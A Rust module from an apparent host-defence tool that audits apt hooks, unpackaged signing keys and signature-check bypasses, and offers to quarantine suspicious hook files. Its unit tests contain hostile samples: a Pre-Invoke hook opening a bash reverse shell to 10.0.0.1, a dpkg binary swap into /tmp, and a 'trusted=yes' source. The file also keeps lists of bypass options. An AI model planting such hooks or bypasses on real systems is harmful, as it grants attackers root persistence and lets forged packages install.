//! apt hooks and trusted signing keys.
//!
//! apt runs `Pre-Invoke`, `Post-Invoke`, `Pre-Install-Pkgs` and
//! `DPkg::Tools::Options` commands as root on every apt or dpkg call. A hook
//! dropped into `/etc/apt/apt.conf.d` therefore fires the next time anyone,
//! including this tool or unattended-upgrades, touches a package. Packages
//! ship hooks of their own, so only files no package owns, or that changed
//! since their package installed them, are reported.
//!
//! An unpackaged or modified key in a trusted keyring directory lets a repository signed
//! by it supply packages. Admins add these for third-party repos, so keys are
//! reported for review and never touched.
//!
//! Hooks are found by their full option path, so the nested form
//! (`DPkg { Post-Invoke { "cmd"; }; };`) counts the same as the flat one, and
//! `Dir::Bin::*` (which swaps out a binary apt runs as root, such as dpkg)
//! counts as a hook. `#include` lines, which apt follows to any path, are
//! followed too, and a file with an include counts as a hook file. When a
//! file has a hook, its whole effective text is shown and scanned, not just
//! the line naming the key.
//!
//! Settings that turn off or route around apt's signature checks are
//! reported wherever they are: `[trusted=yes]` and its `allow-*` siblings in
//! one-line sources, `Trusted: yes` and friends in deb822 `.sources`, an
//! inline `Signed-By:` key block, and `AllowUnauthenticated` /
//! `AllowInsecureRepositories` style options. `--verify-signed-packages`
//! relies on that chain, so it uses [`signature_bypasses`] too.
//!
//! Interactive runs offer to quarantine each hook file (apt stops reading
//! it). Elsewhere the finding carries the same action for the operator.

use std::path::{Path, PathBuf};

use crate::core::pkg::PkgVerifier;
use crate::core::scan::{read_text_file, suspicious_matches};
use crate::core::{
    Action, DefenderContext, Finding, Result, Severity, Verdict, prompt_yes, require_root,
};

/// The top-level apt config file.
const APT_CONF: &str = "/etc/apt/apt.conf";
/// apt config drop-in directory.
const APT_CONF_D: &str = "/etc/apt/apt.conf.d";
/// Directories whose keys apt may trust for package signatures.
const KEYRING_DIRS: &[&str] = &[
    "/etc/apt/trusted.gpg.d",
    "/etc/apt/keyrings",
    "/usr/share/keyrings",
];
/// The legacy single keyring every repository is trusted against.
const LEGACY_KEYRING: &str = "/etc/apt/trusted.gpg";
/// Option names (lower case) that make apt or dpkg run a command. Matched
/// anywhere in an option's full `::` path.
const HOOK_KEYS: &[&str] = &[
    "pre-invoke",
    "post-invoke",
    "pre-install-pkgs",
    "post-invoke-success",
    "tools::options",
];
/// Option path prefix that replaces a binary apt runs (`Dir::Bin::dpkg`,
/// `Dir::Bin::Methods`, ...).
const BIN_PREFIX: &str = "dir::bin";
/// How many config files `#include` may pull in before following stops.
const MAX_INCLUDED: usize = 64;
/// One-line sources and deb822 `.sources` files.
const SOURCES_LIST: &str = "/etc/apt/sources.list";
/// Drop-in directory for sources.
const SOURCES_D: &str = "/etc/apt/sources.list.d";
/// One-line source options (lower case) that weaken signature checking.
const LIST_BYPASSES: &[&str] = &[
    "trusted=yes",
    "allow-insecure=yes",
    "allow-weak=yes",
    "allow-downgrade-to-insecure=yes",
];
/// deb822 fields (lower case) that weaken signature checking when `yes`.
const DEB822_BYPASSES: &[&str] = &[
    "trusted",
    "allow-insecure",
    "allow-weak",
    "allow-downgrade-to-insecure",
];
/// apt.conf options (full path, lower case) that weaken signature checking
/// when true.
const CONF_BYPASSES: &[&str] = &[
    "apt::get::allowunauthenticated",
    "acquire::allowinsecurerepositories",
    "acquire::allowdowngradetoinsecurerepositories",
    "acquire::allowweakrepositories",
];
/// Marker of an ASCII-armoured key embedded in a source.
const INLINE_KEY: &str = "BEGIN PGP PUBLIC KEY BLOCK";

/// An apt config file that runs commands and is not exactly what a package
/// installed.
#[derive(Debug)]
pub struct HookFile {
    /// The config file.
    pub path: PathBuf,
    /// The package that installed it, when it is a packaged file someone
    /// edited afterwards; `None` when no package owns it.
    pub package: Option<String>,
    /// The lines that define hooks.
    pub directives: Vec<String>,
    /// Dangerous patterns in those lines.
    pub reasons: Vec<&'static str>,
}

/// Report unpackaged apt hooks and signing keys, offering to quarantine hooks.
pub fn run(ctx: &DefenderContext) -> Result {
    if !Path::new("/etc/apt").is_dir() {
        ctx.log_msg("[+] No /etc/apt — skipping apt hook audit");
        return Ok(());
    }
    // Ownership alone is not trust: a Post-Invoke appended to a packaged
    // apt.conf.d file is still owned by that package.
    let verifier = PkgVerifier::new();

    let mut configs = vec![PathBuf::from(APT_CONF)];
    configs.extend(files_in(Path::new(APT_CONF_D)));
    let configs = with_includes(configs);
    let key_files: Vec<PathBuf> = KEYRING_DIRS
        .iter()
        .flat_map(|d| files_in(Path::new(d)))
        .collect();
    verifier.prime(&configs);
    verifier.prime(&key_files);

    let hooks: Vec<HookFile> = configs
        .into_iter()
        .filter(|p| !verifier.is_pristine(p))
        .filter_map(|p| {
            let text = read_text_file(&p)?;
            let mut hook = hook_file(&p, &text)?;
            hook.package = verifier.owner(&p);
            Some(hook)
        })
        .collect();

    let keys: Vec<PathBuf> = key_files
        .into_iter()
        .filter(|p| !verifier.is_pristine(p))
        .collect();
    let legacy = Path::new(LEGACY_KEYRING).is_file();

    for key in &keys {
        report_key(ctx, key);
    }
    let bypasses = signature_bypasses();
    for b in &bypasses {
        report_bypass(ctx, b);
    }
    if legacy {
        report_legacy_keyring(ctx);
    }

    if ctx.interactive() {
        review_hooks(ctx, &hooks)?;
    } else {
        for hook in &hooks {
            report_hook(ctx, hook);
        }
    }

    ctx.log_msg(&format!(
        "[✓] apt audit: {} unpackaged or modified hook file(s), {} unpackaged or modified \
         key(s), {} signature bypass(es){}",
        hooks.len(),
        keys.len(),
        bypasses.len(),
        if legacy {
            ", legacy keyring present"
        } else {
            ""
        }
    ));
    Ok(())
}

/// Regular files directly inside `dir`, sorted.
fn files_in(dir: &Path) -> Vec<PathBuf> {
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_file())
        .collect();
    files.sort();
    files
}

/// `configs` plus every file their `#include` lines pull in, transitively,
/// each once, up to [`MAX_INCLUDED`] extra files. A relative include is
/// taken from the including file's directory; a directory includes every
/// file in it.
fn with_includes(configs: Vec<PathBuf>) -> Vec<PathBuf> {
    let mut all = configs.clone();
    let mut queue = configs;
    let mut added = 0;
    while let Some(file) = queue.pop() {
        let Some(text) = read_text_file(&file) else {
            continue;
        };
        for inc in include_targets(&text) {
            let target = match file.parent() {
                Some(dir) if !inc.starts_with('/') => dir.join(&inc),
                _ => PathBuf::from(&inc),
            };
            let found = if target.is_dir() {
                files_in(&target)
            } else {
                vec![target]
            };
            for f in found {
                if added < MAX_INCLUDED && !all.contains(&f) {
                    added += 1;
                    all.push(f.clone());
                    queue.push(f);
                }
            }
        }
    }
    all
}

/// The paths named by `#include` lines (`#include "/x";` or `#include /x;`).
pub fn include_targets(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(|l| l.trim().strip_prefix("#include"))
        .map(|rest| {
            rest.trim()
                .trim_end_matches(';')
                .trim()
                .trim_matches('"')
                .to_string()
        })
        .filter(|p| !p.is_empty())
        .collect()
}

/// apt config text with `//` and `/* */` comments and `#` directive lines
/// removed. Comment markers inside quoted values are kept.
fn strip_comments(text: &str) -> String {
    let mut out = String::new();
    for line in text.lines() {
        if line.trim_start().starts_with('#') {
            out.push('\n');
            continue;
        }
        out.push_str(line);
        out.push('\n');
    }
    let (mut clean, mut chars) = (String::new(), out.chars().peekable());
    let mut quoted = false;
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                quoted = !quoted;
                clean.push(c);
            }
            '/' if !quoted && chars.peek() == Some(&'/') => {
                for n in chars.by_ref() {
                    if n == '\n' {
                        clean.push('\n');
                        break;
                    }
                }
            }
            '/' if !quoted && chars.peek() == Some(&'*') => {
                chars.next();
                let mut prev = ' ';
                for n in chars.by_ref() {
                    if prev == '*' && n == '/' {
                        break;
                    }
                    prev = n;
                }
            }
            _ => clean.push(c),
        }
    }
    clean
}

/// One option set in an apt config file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AptOption {
    /// Full `::` path, lower case: `dpkg::post-invoke` for both
    /// `DPkg::Post-Invoke {...}` and `DPkg { Post-Invoke {...}; };`.
    pub key: String,
    /// The value, for a plain setting or a list entry.
    pub value: Option<String>,
}

/// Every option set in apt config text, with the full path of nested scopes.
/// A scope (`Name {`) is listed itself, with no value, and each quoted entry
/// inside a list scope is listed under the scope's path.
pub fn apt_options(text: &str) -> Vec<AptOption> {
    let clean = strip_comments(text);
    let mut out = Vec::new();
    let mut scope: Vec<String> = Vec::new();
    let mut key: Option<String> = None;
    let mut value: Option<String> = None;
    let path = |scope: &[String], k: &str| {
        let mut parts: Vec<&str> = scope.iter().map(String::as_str).collect();
        if !k.is_empty() {
            parts.push(k);
        }
        parts.join("::").to_ascii_lowercase()
    };
    let mut chars = clean.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            c if c.is_whitespace() => {}
            '"' => {
                let s: String = chars.by_ref().take_while(|&n| n != '"').collect();
                match key {
                    Some(_) => value = Some(s),
                    None => out.push(AptOption {
                        key: path(&scope, ""),
                        value: Some(s),
                    }),
                }
            }
            '{' => {
                let k = key.take().unwrap_or_default();
                value = None;
                out.push(AptOption {
                    key: path(&scope, &k),
                    value: None,
                });
                scope.push(k);
            }
            '}' => {
                scope.pop();
                key = None;
                value = None;
            }
            ';' => {
                if let Some(k) = key.take() {
                    out.push(AptOption {
                        key: path(&scope, &k),
                        value: value.take(),
                    });
                }
            }
            _ => {
                let mut word = String::from(c);
                while let Some(&n) = chars.peek() {
                    if n.is_whitespace() || "{};\"".contains(n) {
                        break;
                    }
                    word.push(n);
                    chars.next();
                }
                if key.is_none() {
                    key = Some(word);
                } else {
                    value = Some(word);
                }
            }
        }
    }
    out
}

/// Whether an option path makes apt run a command or a replacement binary.
pub fn is_hook_key(key: &str) -> bool {
    HOOK_KEYS.iter().any(|k| key.contains(k)) || key.starts_with(BIN_PREFIX)
}

/// The hook definitions in one apt config file, or `None` if it has none.
/// A file with a hook, or an `#include`, is shown and scanned whole: the
/// command of a nested hook sits on a different line from its key.
pub fn hook_file(path: &Path, text: &str) -> Option<HookFile> {
    let has_hook = apt_options(text).iter().any(|o| is_hook_key(&o.key));
    if !has_hook && include_targets(text).is_empty() {
        return None;
    }
    let directives = config_lines(text);
    let reasons = suspicious_matches(&directives.join("\n"));
    Some(HookFile {
        path: path.to_path_buf(),
        package: None,
        directives,
        reasons,
    })
}

/// The non-comment lines of apt config text, `#include` lines kept.
pub fn config_lines(text: &str) -> Vec<String> {
    let clean = strip_comments(text);
    let includes = text
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("#include"));
    includes
        .chain(clean.lines().map(str::trim).filter(|l| !l.is_empty()))
        .map(str::to_string)
        .collect()
}

/// A setting that weakens or routes around apt's signature checking.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Bypass {
    /// The file it is in.
    pub path: PathBuf,
    /// What it does, with the offending line or option.
    pub what: String,
    /// Whether it turns checking off (rather than embedding a key inline,
    /// which still checks, but against a key no keyring audit sees).
    pub disables: bool,
}

/// Every signature bypass in apt's sources and config.
pub fn signature_bypasses() -> Vec<Bypass> {
    let mut found = Vec::new();
    let mut sources = vec![PathBuf::from(SOURCES_LIST)];
    sources.extend(files_in(Path::new(SOURCES_D)));
    for path in sources {
        let Some(text) = read_text_file(&path) else {
            continue;
        };
        let deb822 = path.extension().is_some_and(|e| e == "sources");
        let hits = if deb822 {
            deb822_bypasses(&text)
        } else {
            list_bypasses(&text)
        };
        found.extend(hits.into_iter().map(|(what, disables)| Bypass {
            path: path.clone(),
            what,
            disables,
        }));
    }
    let mut configs = vec![PathBuf::from(APT_CONF)];
    configs.extend(files_in(Path::new(APT_CONF_D)));
    for path in with_includes(configs) {
        let Some(text) = read_text_file(&path) else {
            continue;
        };
        found.extend(conf_bypasses(&text).into_iter().map(|what| Bypass {
            path: path.clone(),
            what,
            disables: true,
        }));
    }
    found
}

/// Bypassing options in one-line sources (`deb [trusted=yes] ...`).
pub fn list_bypasses(text: &str) -> Vec<(String, bool)> {
    text.lines()
        .map(str::trim)
        .filter(|l| l.starts_with("deb"))
        .filter_map(|l| {
            let opts = l.split_once('[')?.1.split_once(']')?.0.to_ascii_lowercase();
            opts.split_whitespace()
                .any(|o| LIST_BYPASSES.contains(&o))
                .then(|| (l.to_string(), true))
        })
        .collect()
}

/// Bypassing fields in deb822 `.sources` text: `Trusted: yes` and the
/// `Allow-*` fields, and a `Signed-By:` that embeds a key block.
pub fn deb822_bypasses(text: &str) -> Vec<(String, bool)> {
    let mut found = Vec::new();
    let mut field = String::new();
    for line in text.lines() {
        if line.starts_with([' ', '\t']) {
            if field == "signed-by" && line.contains(INLINE_KEY) {
                found.push(("Signed-By: inline key block".to_string(), false));
            }
            continue;
        }
        let Some((name, value)) = line.split_once(':') else {
            field.clear();
            continue;
        };
        field = name.trim().to_ascii_lowercase();
        let value = value.trim();
        if DEB822_BYPASSES.contains(&field.as_str()) && value.eq_ignore_ascii_case("yes") {
            found.push((line.trim().to_string(), true));
        }
        if field == "signed-by" && value.contains(INLINE_KEY) {
            found.push(("Signed-By: inline key block".to_string(), false));
        }
    }
    found.dedup();
    found
}

/// apt.conf options that turn signature checking off.
pub fn conf_bypasses(text: &str) -> Vec<String> {
    apt_options(text)
        .into_iter()
        .filter(|o| CONF_BYPASSES.contains(&o.key.as_str()))
        .filter(|o| {
            o.value.as_deref().is_some_and(|v| {
                matches!(v.to_ascii_lowercase().as_str(), "true" | "yes" | "1" | "on")
            })
        })
        .map(|o| format!("{} \"{}\"", o.key, o.value.unwrap_or_default()))
        .collect()
}

/// Emit a finding for a signature bypass.
fn report_bypass(ctx: &DefenderContext, b: &Bypass) {
    ctx.emit(
        Finding::new(
            if b.disables {
                Severity::Critical
            } else {
                Severity::Medium
            },
            "apt_hooks",
            format!("apt signature bypass in {}", b.path.display()),
            format!("file: {}\nsetting: {}", b.path.display(), b.what),
        )
        .with_path(b.path.clone())
        .with_context("setting", b.what.clone())
        .with_verdict(
            Verdict::Investigate,
            if b.disables {
                "This lets apt install packages whose signatures are missing or not \
                 checked, so a malicious repository or mirror can supply anything, and \
                 --verify-signed-packages cannot be trusted while it is here. Remove it \
                 unless the team added it on purpose."
            } else {
                "This source carries its own signing key instead of naming a keyring \
                 file, so the keyring audit never sees the key. Confirm it is the \
                 vendor's key."
            },
        )
        .with_action(Action::Manual(format!(
            "remove `{}` from {}",
            b.what,
            b.path.display()
        ))),
    );
}

/// CLI review: show each hook file and offer to quarantine it.
fn review_hooks(ctx: &DefenderContext, hooks: &[HookFile]) -> Result {
    if hooks.is_empty() {
        return Ok(());
    }
    let is_root = require_root().is_ok();
    println!(
        "[!] {} unpackaged or modified apt hook file(s):",
        hooks.len()
    );
    for hook in hooks {
        println!("    {}", hook.path.display());
        if let Some(pkg) = &hook.package {
            println!(
                "      [!] Changed since package {pkg} installed it \
                 (restore with: apt-get install --reinstall {pkg})"
            );
        }
        for d in &hook.directives {
            println!("      {d}");
        }
        if !hook.reasons.is_empty() {
            println!("      [!] {}", hook.reasons.join(", "));
        }
        if !is_root {
            println!("      [!] Not running as root — skipping quarantine option.");
            continue;
        }
        if prompt_yes(&format!(
            "[?] Quarantine {}? apt stops running its hooks (y/N)",
            hook.path.display()
        ))? && ctx.remove_path_logged(&hook.path)
        {
            println!("      [+] Moved {} to quarantine", hook.path.display());
        }
    }
    Ok(())
}

/// Emit a finding for one hook file.
fn report_hook(ctx: &DefenderContext, hook: &HookFile) {
    ctx.log_evidence_file(&hook.path);
    let severity = if hook.reasons.is_empty() {
        Severity::High
    } else {
        Severity::Critical
    };
    let patterns = if hook.reasons.is_empty() {
        "none".to_string()
    } else {
        hook.reasons.join(", ")
    };
    ctx.emit(
        Finding::new(
            severity,
            "apt_hooks",
            match &hook.package {
                Some(pkg) => format!("Modified apt hook {} (package {pkg})", hook.path.display()),
                None => format!("Unpackaged apt hook {}", hook.path.display()),
            },
            format!(
                "File: {}\nPatterns: {}\nHooks:\n{}",
                hook.path.display(),
                patterns,
                hook.directives.join("\n")
            ),
        )
        .with_path(hook.path.clone())
        .with_context("hooks", hook.directives.join("\n"))
        .with_context("patterns", patterns)
        .with_verdict(
            Verdict::Remove,
            "No package installed this file as it stands (it is unpackaged, or changed \
             since its package installed it), and apt runs its commands as root on every \
             package operation. Quarantine it before the next apt call; reinstall the \
             owning package if it had one.",
        )
        .with_action(Action::Delete(hook.path.clone())),
    );
}

/// Emit a finding for an unpackaged or modified signing key.
fn report_key(ctx: &DefenderContext, key: &Path) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "apt_hooks",
            format!("Unpackaged or modified apt signing key {}", key.display()),
            format!("Key: {}", key.display()),
        )
        .with_path(key.to_path_buf())
        .with_verdict(
            Verdict::Investigate,
            "Packages signed by this key may be accepted. Third-party repos add keys \
             like this; confirm a source you trust references it.",
        )
        .with_action(Action::Manual(format!(
            "confirm which apt source uses {}",
            key.display()
        ))),
    );
}

/// Emit a finding for the legacy global keyring.
fn report_legacy_keyring(ctx: &DefenderContext) {
    ctx.emit(
        Finding::new(
            Severity::Medium,
            "apt_hooks",
            format!("Legacy apt keyring {LEGACY_KEYRING} present"),
            "Every key in this keyring is trusted for every repository.",
        )
        .with_path(PathBuf::from(LEGACY_KEYRING))
        .with_verdict(
            Verdict::Investigate,
            "Modern installs keep keys per repository. List the keys with \
             `gpg --no-default-keyring --keyring /etc/apt/trusted.gpg --list-keys` \
             and check each one.",
        )
        .with_action(Action::Manual(format!(
            "review the keys in {LEGACY_KEYRING}"
        ))),
    );
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flat_and_nested_hooks_are_found_by_full_path() {
        let text = r#"
// comment mentioning Pre-Invoke
DPkg::Pre-Invoke { "/tmp/x"; };
APT::Update::Post-Invoke-Success { "touch /var/lib/stamp"; };
DPkg {
  Post-Invoke {
    "id";
  };
};
APT::Periodic::Update-Package-Lists "1";
"#;
        let opts = apt_options(text);
        let hooks: Vec<(&str, Option<&str>)> = opts
            .iter()
            .filter(|o| is_hook_key(&o.key) && o.value.is_some())
            .map(|o| (o.key.as_str(), o.value.as_deref()))
            .collect();
        assert_eq!(
            hooks,
            vec![
                ("dpkg::pre-invoke", Some("/tmp/x")),
                (
                    "apt::update::post-invoke-success",
                    Some("touch /var/lib/stamp")
                ),
                ("dpkg::post-invoke", Some("id")),
            ]
        );
        let hook = hook_file(Path::new("/x"), text).unwrap();
        assert!(
            hook.directives.iter().any(|d| d == "\"id\";"),
            "the nested command line itself is shown: {:?}",
            hook.directives
        );
        assert!(!hook.directives.iter().any(|d| d.contains("comment")));
    }

    #[test]
    fn tools_options_and_dir_bin_are_hooks() {
        let tools = "DPkg::Tools::Options::/usr/bin/evil \"\";\n";
        assert!(hook_file(Path::new("/x"), tools).is_some());
        let bin = "Dir { Bin { dpkg \"/tmp/.d/dpkg\"; }; };\n";
        assert!(
            apt_options(bin)
                .iter()
                .any(|o| o.key == "dir::bin::dpkg" && o.value.as_deref() == Some("/tmp/.d/dpkg"))
        );
        assert!(hook_file(Path::new("/x"), bin).is_some());
    }

    #[test]
    fn includes_are_seen_and_make_a_hook_file() {
        let text = "#include \"/var/tmp/.x.conf\";\n# a comment\n#include /opt/y;\n";
        assert_eq!(include_targets(text), vec!["/var/tmp/.x.conf", "/opt/y"]);
        let hook = hook_file(Path::new("/x"), text).unwrap();
        assert_eq!(hook.directives.len(), 2);
    }

    #[test]
    fn comment_markers_inside_values_are_kept() {
        let text = "Acquire::http::Proxy \"http://proxy:3128/\"; /* c */ // tail\n";
        let opts = apt_options(text);
        assert_eq!(opts[0].value.as_deref(), Some("http://proxy:3128/"));
    }

    #[test]
    fn signature_bypasses_are_found_in_every_format() {
        let list = "deb [arch=amd64 trusted=yes] http://evil/ ./\n\
                    deb [signed-by=/etc/apt/keyrings/x.gpg] http://ok/ stable main\n";
        assert_eq!(list_bypasses(list).len(), 1);
        let deb822 = "Types: deb\nURIs: http://evil/\nTrusted: yes\nSigned-By:\n \
                      -----BEGIN PGP PUBLIC KEY BLOCK-----\n .\n mQINB\n";
        let found = deb822_bypasses(deb822);
        assert_eq!(found.len(), 2, "{found:?}");
        assert!(found[0].1 && !found[1].1);
        let conf = "APT { Get { AllowUnauthenticated \"true\"; }; };\n\
                    Acquire::AllowInsecureRepositories \"false\";\n";
        assert_eq!(
            conf_bypasses(conf),
            vec!["apt::get::allowunauthenticated \"true\""]
        );
    }

    #[test]
    fn a_file_without_hooks_is_not_reported() {
        let text = "APT::Install-Recommends \"0\";\nAcquire::Retries \"3\";\n";
        assert!(hook_file(Path::new("/etc/apt/apt.conf.d/99local"), text).is_none());
    }

    #[test]
    fn a_reverse_shell_hook_carries_reasons() {
        let text = "DPkg::Pre-Invoke {\"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\";};\n";
        let hook = hook_file(Path::new("/etc/apt/apt.conf.d/00x"), text).unwrap();
        assert!(!hook.reasons.is_empty());
    }
}
